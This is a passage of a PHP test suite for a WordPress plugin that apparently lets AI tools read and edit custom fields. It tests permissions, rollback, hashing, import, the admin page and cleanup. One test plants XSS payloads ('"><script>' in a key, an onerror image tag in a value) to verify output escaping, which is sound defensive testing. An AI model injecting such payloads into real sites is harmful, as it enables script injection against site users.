		return [ [ 'name' => 'ysmcp160_text', 'label' => '別的來源', 'writable' => true, 'storage' => [ 'kind' => $this->kind, 'key' => 'ysmcp160_text' ] ] ];
	}
	public function read( string $object_type, string $subtype, $object_id, array $names, array $opts ): array {
		return [ 'ysmcp160_text' => '別的值' ];
	}
	public function prepare( string $object_type, string $subtype, $object_id, array $values, array $ctx ): array {
		return [ 'prepared' => $values, 'errors' => [], 'warnings' => [], 'after' => $values ];
	}
	public function write( string $object_type, string $subtype, $object_id, array $prepared ) {
		return true;
	}
};
$t_ids = array_keys( YSFieldRegistry::providers() );
$t_ok( '[I] 排在所有來源最後', 'site' === end( $t_ids ) && 'meta' === reset( $t_ids ), $t_ids );
$t_same = static fn( $list ) => array_merge( $list, [ $t_provider( 'ysmcp160x', 'meta' ) ] );
add_filter( 'ys_mcp_field_providers', $t_same );
$s = $t_schema( $t_a );
$t_ok( '[I] 同一個鍵別的來源也開放：用別的來源，不重複列', 'ysmcp160x' === ( $s['ysmcp160_text']['provider'] ?? '' ) && ! isset( $s['site:ysmcp160_text'] ) );
$r = $t_open( [ 'ysmcp160_text' => [ 'write', 'text', '搶' ] ] );
$t_ok( '[I] 別的來源已開放時不能再開（訊息寫是誰開放的）', false === ( $r['success'] ?? null ) && false !== strpos( (string) ( $r['data']['message'] ?? '' ), 'ysmcp160x' ), $r );
remove_filter( 'ys_mcp_field_providers', $t_same );
$t_diff = static fn( $list ) => array_merge( $list, [ $t_provider( 'ysmcp160x', 'other' ) ] );
add_filter( 'ys_mcp_field_providers', $t_diff );
$s = $t_schema( $t_a );
$t_ok( '[I] 名稱一樣、存在別的地方：別的來源保留原名，這個加 site:', 'ysmcp160x' === ( $s['ysmcp160_text']['provider'] ?? '' ) && 'site' === ( $s['site:ysmcp160_text']['provider'] ?? '' ), array_keys( $s ) );
remove_filter( 'ys_mcp_field_providers', $t_diff );
$t_fake = static fn( $list ) => array_merge( $list, [ $t_provider( 'site', 'meta' ) ] );
add_filter( 'ys_mcp_field_providers', $t_fake );
$t_ok( '[I] 別的外掛不能冒用 site 這個代號', '價格備註 x' === ( $t_schema( $t_a )['ysmcp160_text']['label'] ?? '' ) );
remove_filter( 'ys_mcp_field_providers', $t_fake );
register_post_meta( 'ysmcp160', 'ysmcp160_url', [ 'type' => 'string', 'single' => true, 'show_in_rest' => true ] );
$t_ok( '[I] 開放之後，外掛自己把同一個鍵註冊了：改用已註冊的規則', 'meta' === ( $t_schema( $t_a )['ysmcp160_url']['provider'] ?? '' ) );
unregister_post_meta( 'ysmcp160', 'ysmcp160_url' );

/* ───── J 權限 ───── */

$r = $t_open( [ '_ysmcp160_flag' => [ 'write', 'text', '內部旗標' ] ] );
$t_ok( '[J] _ 開頭的鍵可以開放', true === ( $r['success'] ?? null ), $r );
$t_mine = $t_post( [ '_ysmcp160_flag' => 'a', 'ysmcp160_text' => '作者的' ], '作者的', $t_author_id );
wp_set_current_user( $t_author_id );
$t_ok( '[J] 前提：WordPress 本身不准改 _ 開頭的鍵', ! current_user_can( 'edit_post_meta', $t_mine, '_ysmcp160_flag' ) && current_user_can( 'edit_post', $t_mine ) );
$x = $t_update( $t_mine, [ '_ysmcp160_flag' => 'b' ] );
$t_ok( '[J] 作者改自己的文章：照管理員開放的放行', ! is_wp_error( $x ) && [ 'b' ] === $t_raw( $t_mine, '_ysmcp160_flag' ), $t_msg( $x ) );
$p = YSFieldRegistry::prepare( 'post', 'ysmcp160', $t_a, [ '_ysmcp160_flag' => 'c' ] );
$t_ok( '[J] 作者改別人的文章：擋下', [] !== $p['errors'] && [] === $p['prepared'] && [ 'a' ] === $t_raw( $t_a, '_ysmcp160_flag' ), $p['errors'] );
$t_direct = ( new \YangSheep\MCP\Fields\YSAdminFieldProvider() )->prepare( 'post', 'ysmcp160', $t_a, [ '_ysmcp160_flag' => 'c' ], [] );
$t_ok( '[J] 提供者自己也檢查能不能改這個物件（不只靠外層）', [ 'ys_mcp_forbidden' ] === array_column( $t_direct['errors'], 'code' ) && [] === $t_direct['prepared'], $t_direct );
// 外掛自己寫了 _ 開頭那個鍵的權限：照外掛的。
$t_auth = static fn( $allowed, $key, $id, $user ) => user_can( $user, 'manage_options' );
foreach ( [ 'auth_post_meta__ysmcp160_flag', 'auth_post_meta__ysmcp160_flag_for_ysmcp160' ] as $t_hook ) {
	add_filter( $t_hook, $t_auth, 10, 4 );
	$x = $t_update( $t_mine, [ '_ysmcp160_flag' => 'c' ] );
	$t_ok( '[J] 外掛自己規定 _ 開頭那個鍵誰能改：照外掛的擋（' . $t_hook . '）', is_wp_error( $x ) && [ 'b' ] === $t_raw( $t_mine, '_ysmcp160_flag' ), $t_msg( $x ) );
	wp_set_current_user( $t_admin );
	$x = $t_update( $t_mine, [ '_ysmcp160_flag' => 'b2' ] );
	$t_ok( '[J] 外掛准的人照樣能改（' . $t_hook . '）', ! is_wp_error( $x ) && [ 'b2' ] === $t_raw( $t_mine, '_ysmcp160_flag' ), $t_msg( $x ) );
	update_post_meta( $t_mine, '_ysmcp160_flag', 'b' );
	wp_set_current_user( $t_author_id );
	remove_filter( $t_hook, $t_auth, 10 );
}
register_post_meta( 'ysmcp160', '_ysmcp160_flag', [ 'type' => 'string', 'single' => true ] );
$x = $t_update( $t_mine, [ '_ysmcp160_flag' => 'd' ] );
$t_ok( '[J] 外掛只有註冊、沒寫權限（WordPress 自己補「不准」）：照管理員開放的放行', ! is_wp_error( $x ) && [ 'd' ] === $t_raw( $t_mine, '_ysmcp160_flag' ), $t_msg( $x ) );
unregister_post_meta( 'ysmcp160', '_ysmcp160_flag' );
add_filter( 'auth_post_meta_ysmcp160_text', '__return_false' );
$x = $t_update( $t_mine, [ 'ysmcp160_text' => '改' ] );
$t_ok( '[J] 沒有 _ 開頭的鍵照原本的逐鍵權限（別的外掛擋下的照樣擋）', is_wp_error( $x ) && [ '作者的' ] === $t_raw( $t_mine, 'ysmcp160_text' ), $t_msg( $x ) );
remove_filter( 'auth_post_meta_ysmcp160_text', '__return_false' );
wp_set_current_user( $t_admin );

update_user_meta( $t_editor_id, 'ysmcp160_level', 'gold' );
update_user_meta( $t_admin, 'ysmcp160_level', 'vip' );
$r = $t_open( [ 'ysmcp160_level' => [ 'write', 'text', '會員等級' ] ], 'user', '' );
$t_ok( '[J] 使用者欄位可以開放', true === ( $r['success'] ?? null ) && isset( $t_schema( $t_editor_id, 'user', '' )['ysmcp160_level'] ), $r );
$x = $t_update( $t_editor_id, [ 'ysmcp160_level' => 'silver' ], 'user' );
$t_ok( '[J] 能管理使用者的人可以改', ! is_wp_error( $x ) && [ 'silver' ] === $t_raw( $t_editor_id, 'ysmcp160_level', 'usermeta', 'user_id' ), $t_msg( $x ) );
wp_set_current_user( $t_editor_id );
$x = $t_update( $t_editor_id, [ 'ysmcp160_level' => 'vip' ], 'user' );
$t_ok( '[J] 本人不能改自己的（避免自己升會員等級）', is_wp_error( $x ) && [ 'silver' ] === $t_raw( $t_editor_id, 'ysmcp160_level', 'usermeta', 'user_id' ), $t_msg( $x ) );
$get = YSFieldTools::get( [ 'object_type' => 'user', 'object_id' => $t_editor_id ] );
$t_ok( '[J] 本人也讀不到自己的（例如內部評語），fields-schema 也沒有', ! is_wp_error( $get ) && false === strpos( (string) wp_json_encode( $get, JSON_UNESCAPED_UNICODE ), 'silver' ) && ! isset( $t_schema( $t_editor_id, 'user', '' )['ysmcp160_level'] ) && [] === ( new \YangSheep\MCP\Fields\YSAdminFieldProvider() )->read( 'user', '', $t_editor_id, [ 'ysmcp160_level' ], [] ), $get );
wp_set_current_user( $t_admin );
update_user_meta( $t_editor_id, '_ysmcp160_rank', 'a' );
$t_open( [ '_ysmcp160_rank' => [ 'write', 'text' ] ], 'user', '' );
$t_deny_all = static fn() => false;
add_filter( 'auth_user_meta__ysmcp160_rank_for_user', $t_deny_all );
$x = $t_update( $t_editor_id, [ '_ysmcp160_rank' => 'b' ], 'user' );
remove_filter( 'auth_user_meta__ysmcp160_rank_for_user', $t_deny_all );
$y = $t_update( $t_editor_id, [ '_ysmcp160_rank' => 'c' ], 'user' );
$t_ok( '[J] 使用者的 _ 開頭欄位：外掛規定不准就擋，沒有規定就放行', is_wp_error( $x ) && ! is_wp_error( $y ) && [ 'c' ] === $t_raw( $t_editor_id, '_ysmcp160_rank', 'usermeta', 'user_id' ), [ $t_msg( $x ), $t_msg( $y ) ] );
$t_term = (int) ( wp_insert_term( 'ysmcp160 甲類', 'ysmcp160_tax' )['term_id'] ?? 0 );
add_term_meta( $t_term, 'ysmcp160_color', '#fff' );
$r = $t_open( [ 'ysmcp160_color' => [ 'write', 'text', '色碼' ] ], 'term', 'ysmcp160_tax' );
$x = $t_update( $t_term, [ 'ysmcp160_color' => '#000' ], 'term' );
$t_ok( '[J] 分類項目的欄位可以開放、可以改', true === ( $r['success'] ?? null ) && ! is_wp_error( $x ) && [ '#000' ] === $t_raw( $t_term, 'ysmcp160_color', 'termmeta', 'term_id' ), [ $r, $t_msg( $x ) ] );
$t_ok( '[J] 三種物件各自分開（文章看不到分類、使用者的）', ! isset( $t_schema( $t_a )['ysmcp160_color'] ) && ! isset( $t_schema( $t_a )['ysmcp160_level'] ) && ! isset( $t_schema( 0, 'post', 'page' )['ysmcp160_text'] ) );

/* ───── K 還原與 hash ───── */

$t_block = static fn( $check, $object_id, $key ) => 'ysmcp160_area' === $key ? false : $check;
$t_old   = [ $t_raw( $t_a, 'ysmcp160_num' ), $t_raw( $t_a, 'ysmcp160_area' ), $t_raw( $t_a, 'ysmcp160_url' ) ];
add_filter( 'update_post_metadata', $t_block, 10, 3 );
$x = $t_update( $t_a, [ 'ysmcp160_num' => 1, 'ysmcp160_area' => '寫不進去', 'ysmcp160_url' => '/x/' ] );
remove_filter( 'update_post_metadata', $t_block, 10 );
$t_ok( '[K] 寫到一半失敗：回錯，已經寫的還原', is_wp_error( $x ) && $t_old === [ $t_raw( $t_a, 'ysmcp160_num' ), $t_raw( $t_a, 'ysmcp160_area' ), $t_raw( $t_a, 'ysmcp160_url' ) ], [ $t_msg( $x ), $t_raw( $t_a, 'ysmcp160_num' ) ] );
$h1 = YSFieldRegistry::hash( 'post', 'ysmcp160', $t_a );
update_post_meta( $t_a, 'ysmcp160_phone', '0912345679' );
$h2 = YSFieldRegistry::hash( 'post', 'ysmcp160', $t_a );
$x  = YSFieldTools::update( [ 'object_type' => 'post', 'object_id' => $t_a, 'values' => [ 'ysmcp160_num' => 3 ], 'expected_hash' => $h1 ] );
$t_ok( '[K] 值變了 hash 就變（同樣長度的個資也算），拿舊的 hash 不能寫', $h1 !== $h2 && is_wp_error( $x ), $t_msg( $x ) );
update_post_meta( $t_a, 'ysmcp160_json', '{"a":1,"api_key":"54321gfedcba"}' );
$t_h  = YSFieldRegistry::hash( 'post', 'ysmcp160', $t_a );
$t_ok( '[K] 看不到的金鑰換成同樣長度的，hash 也變', $t_h !== $h2 );
$h2 = $t_h;
$t_open( [ 'ysmcp160_phone' => [ 'off' ] ] );
$h3 = YSFieldRegistry::hash( 'post', 'ysmcp160', $t_a );
$t_ok( '[K] 開放清單變了 hash 也變', $h3 !== $h2 );

/* ───── L 批次匯入 ───── */

$x = YSPostImportTools::import( [ 'rows' => [ [ 'post_type' => 'ysmcp160', 'import_key' => 'ysmcp160-1', 'title' => 'ysmcp160 匯入', 'content' => '<p>x</p>', 'fields' => [ 'ysmcp160_ymd' => '2026-03-04', 'ysmcp160_yes' => true, 'ysmcp160_num' => 7 ] ] ] ] );
$t_new = is_wp_error( $x ) ? 0 : (int) $wpdb->get_var( "SELECT ID FROM {$wpdb->posts} WHERE post_type = 'ysmcp160' AND post_title = 'ysmcp160 匯入'" ); // phpcs:ignore WordPress.DB
$t_ok( '[L] posts-import 的 fields 用得到開放的欄位，存法照網站的', $t_new > 0 && [ '20260304' ] === $t_raw( $t_new, 'ysmcp160_ymd' ) && [ 'yes' ] === $t_raw( $t_new, 'ysmcp160_yes' ) && [ '7' ] === $t_raw( $t_new, 'ysmcp160_num' ), is_wp_error( $x ) ? $t_msg( $x ) : $x );
$x = YSPostImportTools::import( [ 'rows' => [ [ 'post_type' => 'ysmcp160', 'import_key' => 'ysmcp160-2', 'title' => 'ysmcp160 匯入二', 'content' => '<p>x</p>', 'fields' => [ 'ysmcp160_phone' => '1' ] ] ] ] );
$t_ok( '[L] 沒開放（關掉了）的欄位匯入會被擋', 0 === (int) $wpdb->get_var( "SELECT COUNT(*) FROM {$wpdb->posts} WHERE post_type = 'ysmcp160' AND post_title = 'ysmcp160 匯入二'" ), is_wp_error( $x ) ? $t_msg( $x ) : $x ); // phpcs:ignore WordPress.DB

/* ───── N 後台頁面 ───── */

$t_page = static function ( array $query ): string {
	$_GET = $query + [ 'page' => YSAdminMenu::PAGE_SLUG, 'tab' => 'fields' ];
	ob_start();
	YSAdminMenu::render();
	$_GET = [];
	return (string) ob_get_clean();
};

// ACF 在值旁邊存一筆「_鍵 = field_…」：repeater 的子欄位、只套某個分類的欄位群組，問 ACF「這種內容有哪些欄位」看不到，靠這一筆認。
if ( function_exists( 'acf_add_local_field' ) ) {
	acf_add_local_field( [ 'key' => 'field_ysmcp160a', 'name' => 'ysmcp160_t', 'label' => 't', 'type' => 'text', 'parent' => 'group_ysmcp160' ] );
} elseif ( ! function_exists( 'acf_get_field' ) ) {
	function acf_get_field( $key ) { // phpcs:ignore -- 站上沒有 ACF 時的替身
		return 'field_ysmcp160a' === $key ? [ 'key' => $key ] : false;
	}
}
$t_post( [ 'ysmcp160_acf_0_t' => '第一列', '_ysmcp160_acf_0_t' => 'field_ysmcp160a', 'ysmcp160_gone' => '舊欄位', '_ysmcp160_gone' => 'field_ysmcp160gone' ], 'ACF' );
$scan = YSFieldScanner::scan( 'post', 'ysmcp160', true );
$t_ok( '[N] ACF 的欄位代號認得出來，那一筆代號本身不列', 'field_ysmcp160a' === ( $scan['keys']['ysmcp160_acf_0_t']['acf'] ?? '' ) && '' === ( $scan['keys']['ysmcp160_num']['acf'] ?? null ) && ! isset( $scan['keys']['_ysmcp160_acf_0_t'] ) && ! isset( YSFieldScanner::scan( 'post', 'ysmcp160', false )['keys']['_ysmcp160_acf_0_t'] ), array_keys( $scan['keys'] ) );
$r = $t_open( [ 'ysmcp160_acf_0_t' => [ 'write', 'text' ] ] );
$t_ok( '[N] ACF 的欄位不能從這裡開', false === ( $r['success'] ?? null ) && false !== strpos( (string) ( $r['data']['message'] ?? '' ), 'ACF' ), $r );
$t_acf = $t_page( [ 'object' => 'post:ysmcp160', 's' => 'ysmcp160_acf_0_t' ] );
$t_ok( '[N] 頁面標成 ACF、沒有開關；ACF 已經沒有的欄位照樣可以開', false !== strpos( $t_acf, 'AI 本來就能用（ACF）' ) && false === strpos( $t_acf, 'data-ys-mcp-field-access' ) && false !== strpos( $t_page( [ 'object' => 'post:ysmcp160', 's' => 'ysmcp160_gone' ] ), 'data-ys-mcp-field-access' ) );

$t_x = $t_post( [ 'ysmcp160_"><script>x' => '<img src=x onerror=1>', 'ysmcp160_email' => 'someone@example.test' ], '跳脫' );
$html = $t_page( [ 'object' => 'post:ysmcp160' ] );
$t_ok( '[N] 分頁「自訂欄位」在「模組註冊」後面', [ 'modules', 'fields' ] === array_slice( array_keys( YSAdminMenu::TABS ), (int) array_search( 'modules', array_keys( YSAdminMenu::TABS ), true ), 2 ) && '自訂欄位' === YSAdminMenu::TABS['fields'] );
$t_ok( '[N] 鍵與範例值都有跳脫', false !== strpos( $html, 'ysmcp160_&quot;&gt;&lt;script&gt;x' ) && false === strpos( $html, '<script>x' ) && false === strpos( $html, '<img src=x' ) );
$t_ok( '[N] 個資的範例值不顯示、標出個資；金鑰值不顯示', false === strpos( $html, 'someone@example.test' ) && false === strpos( $html, '0912345679' ) && false !== strpos( $html, '個資' ) && false === strpos( $html, 'sk_live_' ) );
$t_big = $t_page( [ 'object' => 'post:ysmcp160_big' ] );
$t_ok( '[N] 個資欄位只有幾種值時，也不把值列成單選的選項', false !== strpos( $t_big, 'ysmcp160_tel_phone' ) && false === strpos( $t_big, '0933111222' ), '選項裡有電話' );
$t_ok( '[N] 已開放的排前面，不能開的在後面並寫原因', strpos( $html, 'ysmcp160_text' ) < strpos( $html, 'ysmcp160_email' ) && strpos( $html, 'ysmcp160_email' ) < strpos( $html, 'ysmcp160_secret' ) && false !== strpos( $html, '不能開放' ) );
$t_ok( '[N] 別的來源已開放的標出來源、沒有開關', 1 === preg_match( '/<code[^>]*>ysmcp160_reg<\/code>.*?<\/tr>/s', $html, $m ) && false === strpos( $m[0], '<select' ) && false !== strpos( $m[0], 'AI 本來就能用（外掛已註冊）' ), $m[0] ?? '' );
$t_ok( '[N] _ 開頭的預設不列，勾了才列', false === strpos( $t_page( [ 'object' => 'post:ysmcp160_big' ] ), '_ysmcp160' ) && false === strpos( $html, '>_price<' ) && false !== strpos( $t_page( [ 'object' => 'post:ysmcp160', 'internal' => '1' ] ), '>_price<' ) );
$t_ok( '[N] 已開放的 _ 欄位不用勾也看得到，件數與範例照樣有', 1 === preg_match( '/<code>_ysmcp160_flag<\/code>.*?<td[^>]*>([\d,]+)<\/td>/s', $html, $m ) && (int) $m[1] > 0, $m[1] ?? $html );
$t_find = $t_page( [ 'object' => 'post:ysmcp160', 's' => '保固' ] );
$t_code_row = $t_page( [ 'object' => 'post:ysmcp160', 's' => 'ysmcp160_track' ] );
$t_ok( '[N] 存程式碼的欄位：沒有「可讀可改」，寫一句原因', false !== strpos( $t_code_row, '>ysmcp160_track<' ) && false === strpos( $t_code_row, 'value="write"' ) && false !== strpos( $t_code_row, 'value="read"' ) && false !== strpos( $t_code_row, '存的是程式碼，只能開只讀。' ) && false === strpos( $t_page( [ 'object' => 'post:ysmcp160', 's' => 'ysmcp160_area' ] ), '程式碼' ) );
$t_open( [ 'ysmcp160_gone' => [ 'write', 'text' ] ] );
$t_post( [ 'ysmcp160_gone' => [ '變成', '陣列' ] ], '後來變陣列' );
$t_ok( '[N] 開成可改之後，有一件變成陣列：畫面停在「只讀」，不會變成「不開放」', 1 === preg_match( '/value="read"\s+selected/', $t_page( [ 'object' => 'post:ysmcp160', 's' => 'ysmcp160_gone' ] ) ) );
$t_open( [ 'ysmcp160_gone' => [ 'off' ] ] );
// 商品變體的 attribute_* 是 WooCommerce 認變體用的（本機沒有 WooCommerce 時註冊替身；一般商品的同名鍵照樣可以開）。
foreach ( [ 'product' => [ 'label' => '商品' ] + $t_type_args, 'product_variation' => [ 'label' => '變體', 'public' => false ] ] as $t_type => $t_args ) {
	if ( ! post_type_exists( $t_type ) ) {
		register_post_type( $t_type, $t_args );
	}
	$t_var = (int) wp_insert_post( [ 'post_type' => $t_type, 'post_status' => 'private', 'post_title' => 'ysmcp160 ' . $t_type ] );
	array_push( $t_files, $t_var );
	add_post_meta( $t_var, 'attribute_ysmcp160', 'red' );
}
$t_attr = static fn( string $type ): string => $t_page( [ 'object' => 'post:' . $type, 's' => 'attribute_ysmcp160' ] );
$r      = $t_open( [ 'attribute_ysmcp160' => [ 'read' ] ], 'post', 'product_variation' );
$t_ok( '[N] 商品變體的 attribute_*：直接送不收，畫面寫原因；一般商品的可以選', false === ( $r['success'] ?? null ) && false !== strpos( $t_attr( 'product_variation' ), '不能開放：WooCommerce 內部用的資料。' ) && false !== strpos( $t_attr( 'product' ), 'data-ys-mcp-field-access' ), $r );
$t_ok( '[N] 搜尋：找得到鍵，也找得到取的名稱', false !== strpos( $t_find, '>ysmcp160_area<' ) && false === strpos( $t_find, '>ysmcp160_num<' ) && false !== strpos( $t_page( [ 'object' => 'post:ysmcp160', 's' => 'YSMCP160_NUM' ] ), '>ysmcp160_num<' ) );
$t_ok( '[N] 不存在、不開放的類型：不出錯，回到預設的類型', false !== strpos( $t_page( [ 'object' => 'post:shop_order' ] ), 'ys-mcp-fields' ) && false === strpos( $t_page( [ 'object' => 'post:shop_order' ] ), 'value="shop_order"' ) );
wp_set_current_user( $t_editor_id );
$t_ok( '[N] 選單頁本身要 manage_options', 'manage_options' === YSAdminMenu::CAPABILITY && ! current_user_can( YSAdminMenu::CAPABILITY ) );
wp_set_current_user( $t_admin );

/* ───── M 關掉 ───── */

$r = $t_open( [ 'ysmcp160_text' => [ 'off' ], 'ysmcp160_num' => [ 'off' ] ] );
$s = $t_schema( $t_a );
$t_ok( '[M] 關掉後 fields-schema 立刻沒有，其他的還在', true === ( $r['success'] ?? null ) && ! isset( $s['ysmcp160_text'] ) && ! isset( $s['ysmcp160_num'] ) && isset( $s['ysmcp160_yes'] ), $r );
$get = YSFieldTools::get( [ 'object_type' => 'post', 'object_id' => $t_a, 'names' => [ 'ysmcp160_text', 'ysmcp160_yes' ] ] );
$t_ok( '[M] fields-get 讀不到、列在不認得的名稱', [ 'ysmcp160_text' ] === ( $get['unknown'] ?? [] ) && ! array_key_exists( 'ysmcp160_text', (array) $get['values'] ), $get );
$t_old = $t_raw( $t_a, 'ysmcp160_text' );
$x     = $t_update( $t_a, [ 'ysmcp160_text' => '改' ] );
$t_ok( '[M] fields-update 改不了，網站上的資料沒有動', is_wp_error( $x ) && $t_old === $t_raw( $t_a, 'ysmcp160_text' ) && [] !== $t_old );
$t_log = (string) $wpdb->get_var( $wpdb->prepare( "SELECT message FROM {$t_audit} WHERE id > %d ORDER BY id DESC", $t_audit_max ) ); // phpcs:ignore WordPress.DB
$t_ok( '[M] 關掉也寫進稽核紀錄', false !== strpos( $t_log, '關閉' ) && false !== strpos( $t_log, 'ysmcp160_text' ), $t_log );
$t_ready = YSFieldRegistry::prepare( 'post', 'ysmcp160', $t_a, [ 'ysmcp160_yes' => true ] );
$t_open( [ 'ysmcp160_yes' => [ 'off' ] ] );
$x = YSFieldRegistry::commit( 'post', 'ysmcp160', $t_a, $t_ready );
$t_ok( '[M] 驗證完、寫入前被關掉：不寫', is_wp_error( $x ) && [ 'no' ] === $t_raw( $t_a, 'ysmcp160_yes' ), $t_msg( $x ) );

/* ───── O 清理 ───── */

// 清單裡已經有不能開的鍵（早先開放、後來才列為受保護；或有人直接改資料庫）。
YSSettings::set( 'open_fields', [ [ 'object_type' => 'post', 'subtype' => 'ysmcp160', 'key' => '_price', 'label' => 'p', 'type' => 'number', 'format' => '', 'access' => 'write', 'options' => [] ] ] );
$x = $t_update( $t_a, [ '_price' => 1 ] );
$t_ok( '[O] 清單裡混進不能開的鍵：看不到也改不了', ! isset( $t_schema( $t_a )['_price'] ) && is_wp_error( $x ) && [ '100' ] === $t_raw( $t_a, '_price' ), $t_msg( $x ) );
YSSettings::set( 'open_fields', [ '壞掉的', [ 'object_type' => 'post' ], [ 'object_type' => 'post', 'subtype' => 'ysmcp160', 'key' => 'ysmcp160_num', 'type' => '沒有這種', 'access' => 'write' ], [ 'object_type' => 'post', 'subtype' => 'ysmcp160', 'key' => 'ysmcp160_num', 'type' => 'number', 'access' => 'write' ] ] );
$t_ok( '[O] 設定裡壞掉的列丟掉，好的留著', 1 === count( (array) YSSettings::get( 'open_fields' ) ) && isset( $t_schema( $t_a )['ysmcp160_num'] ), YSSettings::get( 'open_fields' ) );
// 同一個請求記住清單：開很多欄位時不用每次重新檢查；清單一變就要讀到新的。
$t_many = [];
for ( $i = 0; $i < 1000; $i++ ) {
	$t_many[] = [ 'object_type' => 'post', 'subtype' => 'ysmcp160', 'key' => 'ysmcp160_m' . $i, 'type' => 'text', 'access' => 'read' ];
}
$t_many[] = [ 'object_type' => 'post', 'subtype' => 'product_variation', 'key' => 'attribute_pa_x', 'type' => 'text', 'access' => 'write' ];
YSSettings::set( 'open_fields', array_slice( $t_many, 1 ) );
$t_ok( '[O] 清單裡混進商品變體的 attribute_*：看不到', 999 === count( YSOpenFieldList::rows( 'post', 'ysmcp160' ) ) && [] === YSOpenFieldList::rows( 'post', 'product_variation' ) );
$t_at = microtime( true );
for ( $i = 0; $i < 300; $i++ ) {
	YSOpenFieldList::rows( 'post', 'ysmcp160' );
}
$t_at = microtime( true ) - $t_at;
$t_ok( '[O] 開 1000 個欄位時，同一個請求重複讀清單不會每次重算', $t_at < 1, round( $t_at, 2 ) . ' 秒' );
$wpdb->update( $t_settings, [ 'setting_value' => (string) wp_json_encode( array_slice( $t_many, 0, 2 ) ) ], [ 'setting_key' => 'open_fields' ] ); // phpcs:ignore WordPress.DB
YSSettings::flush_cache();
$t_ok( '[O] 設定快取清掉之後讀得到新的清單', [ 'ysmcp160_m0', 'ysmcp160_m1' ] === array_keys( YSOpenFieldList::rows( 'post', 'ysmcp160' ) ) );
YSSettings::set( 'open_fields', [] );
$t_ok( '[O] 全部關掉時不留提供者', ! isset( YSFieldRegistry::providers()['site'] ) );
add_filter( 'ys_mcp_field_providers', $t_fake );
$t_ok( '[O] 沒有開放任何欄位時，別的外掛也不能用 site 這個代號', ! isset( YSFieldRegistry::providers()['site'] ) );
remove_filter( 'ys_mcp_field_providers', $t_fake );
$t_ok( '[O] 清單在設定表裡，解除安裝刪設定表時一起刪；不寫 wp_options、不用 transient', in_array( 'settings', YSUninstallCleaner::TABLES, true ) && 1 === (int) $wpdb->get_var( "SELECT COUNT(*) FROM {$t_settings} WHERE setting_key = 'open_fields'" ) && 0 === (int) $wpdb->get_var( "SELECT COUNT(*) FROM {$wpdb->options} WHERE option_name LIKE '%open_field%'" ) ); // phpcs:ignore WordPress.DB
$t_cleanup();
$t_left = [
	(int) $wpdb->get_var( "SELECT COUNT(*) FROM {$wpdb->posts} WHERE post_title LIKE 'ysmcp160%'" ), // phpcs:ignore WordPress.DB
	(int) $wpdb->get_var( "SELECT COUNT(*) FROM {$wpdb->postmeta} WHERE meta_key LIKE '%ysmcp160%'" ), // phpcs:ignore WordPress.DB
	(int) $wpdb->get_var( "SELECT COUNT(*) FROM {$wpdb->usermeta} WHERE meta_key LIKE '%ysmcp160%'" ), // phpcs:ignore WordPress.DB
	(int) $wpdb->get_var( "SELECT COUNT(*) FROM {$wpdb->users} WHERE user_login LIKE 'ysmcp160%'" ), // phpcs:ignore WordPress.DB
	(int) $wpdb->get_var( "SELECT COUNT(*) FROM {$wpdb->terms} WHERE name LIKE 'ysmcp160%'" ), // phpcs:ignore WordPress.DB
];
$t_ok( '[O] 測試資料都清掉、開放清單照原樣放回', [ 0, 0, 0, 0, 0 ] === $t_left && ( is_array( $t_saved ) ? $t_saved['setting_value'] : null ) === $wpdb->get_var( "SELECT setting_value FROM {$t_settings} WHERE setting_key = 'open_fields'" ), $t_left ); // phpcs:ignore WordPress.DB
